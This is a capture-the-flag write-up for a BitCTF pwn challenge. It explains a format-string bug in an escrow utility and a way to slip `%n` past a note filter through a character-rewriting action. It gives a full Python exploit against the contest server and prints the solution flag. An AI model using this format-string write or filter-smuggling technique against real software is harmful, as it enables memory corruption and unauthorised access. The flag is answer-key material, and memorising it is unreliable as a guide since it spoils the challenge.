---
title: "Riffhack Escrow Terminal"
ctf: "BitCTF"
date: 2026-06-21
category: pwn
difficulty: medium
points: 200
flag_format: "bitctf{{...}}"
author: "sakib"
---

# Riffhack Escrow Terminal

## Summary

A native escrow utility renders the buyer note with `printf(note)` (format string).
A note validator blocks `%n` and long notes, but the "sync dispute cache" action
rewrites every `~` to `n` — smuggling `%n` past the filter. That same action also marks
a second "dispute snapshot" vault as trusted. Leak the heap, then use the format-string
write to repoint the *active vault* pointer (`bss[0]`) at the already-trusted snapshot,
and finalize to release the payout.

## Solution

### Step 1: Understand the vault state machine (static RE)

The downloadable binary is `Mach-O arm64`; the remote is the equivalent `x86-64 Linux`
build with identical logic (disassemble with `llvm-objdump -d`). Key facts:

- **Option 3 (review note)** calls `printf(note)` with the variadic args on the stack.
  The first three varargs are mode-independent: `arg1 = width` (attacker-controlled),
  `arg2 = 'R'`, **`arg3 = &bss[0]`** — and `bss[0]` is the active-vault pointer.
- **Note validator**: rejects a note only if some `%…` uses conversion letter `n`, or if
  `strlen(note) >= 0x60`. `%p` / `%*c` are allowed.
- **Option 4 (sync dispute cache)** does two things: (a) replaces every `~` with `n` in
  the note, and (b) marks the dispute snapshot at `vault+0x28` trusted
  (`latch=0x51ff`, `mirror=checksum`).
- **Option 5 (finalize)** releases the flag iff `active_vault[0]==0x51ff` and
  `active_vault[2]==(active_vault[0] ^ active_vault[4] ^ 0x2a5a)`.

So: make `bss[0]` point at `vault+0x28` (trusted by option 4) and finalize.

### Step 2: Leak vault, plant `%*c%h~`, repoint the pointer, finalize

Everything happens in one connection (ASLR). `%*c` consumes `arg1` (our width `B`) and
`arg2` (`'R'`) to print exactly `B` chars, then `%hn` writes `B & 0xffff` into
`*arg3 = bss[0]`. Setting `B = (vault+0x28) & 0xffff` moves the active vault to the
trusted snapshot.

```python
import socket, re

HOST, PORT = "67.207.84.236", 1337

def ru(s, m, t=8):
    s.settimeout(t); d = b""
    try:
        while m not in d:
            c = s.recv(65536)
            if not c: break
            d += c
    except socket.timeout: pass
    return d

s = socket.create_connection((HOST, PORT)); ru(s, b"> ")

# --- leak heap to recover vault base ---
s.sendall(b"2\n"); ru(s, b"width> "); s.sendall(b"7\n"); ru(s, b"note> ")
s.sendall(b".".join([b"%p"]*14) + b"\n"); ru(s, b"> ")
s.sendall(b"3\n"); out = ru(s, b"[end review]"); ru(s, b"> ")
vals = [int(x, 16) for x in re.findall(rb"0x[0-9a-f]+", out)]
leaked, offs = vals[5:], [0x7, 0x13, 0x21, 0x2d]; S = set(leaked)
vault = next(b for v in leaked for o in offs
             if all((b := v - o) + oo in S for oo in offs))
B = (vault + 0x28) & 0xffff
assert (vault & 0xffff) + 0x28 < 0x10000          # else reconnect (carry)

# --- plant %n payload (~ dodges the validator) ---
s.sendall(b"2\n"); ru(s, b"width> "); s.sendall(str(B).encode()+b"\n")
ru(s, b"note> "); s.sendall(b"%*c%h~\n"); ru(s, b"> ")
# --- sync: ~->n AND trust the snapshot ---
s.sendall(b"4\n"); ru(s, b"> ")
# --- review: fire %hn, repoint active vault to vault+0x28 ---
s.sendall(b"3\n"); ru(s, b"[end review]"); ru(s, b"> ")
# --- finalize: release payout ---
s.sendall(b"5\n"); final = ru(s, b"> ")
print(re.search(rb"bitctf\{[^}]*\}", final).group(0).decode())
```

The flag uses the double-brace `bitctf{{...}}` format (as printed).

## Flag

```
bitctf{{35cr0w_n0735_wr173_th3_ch3ck}}
```
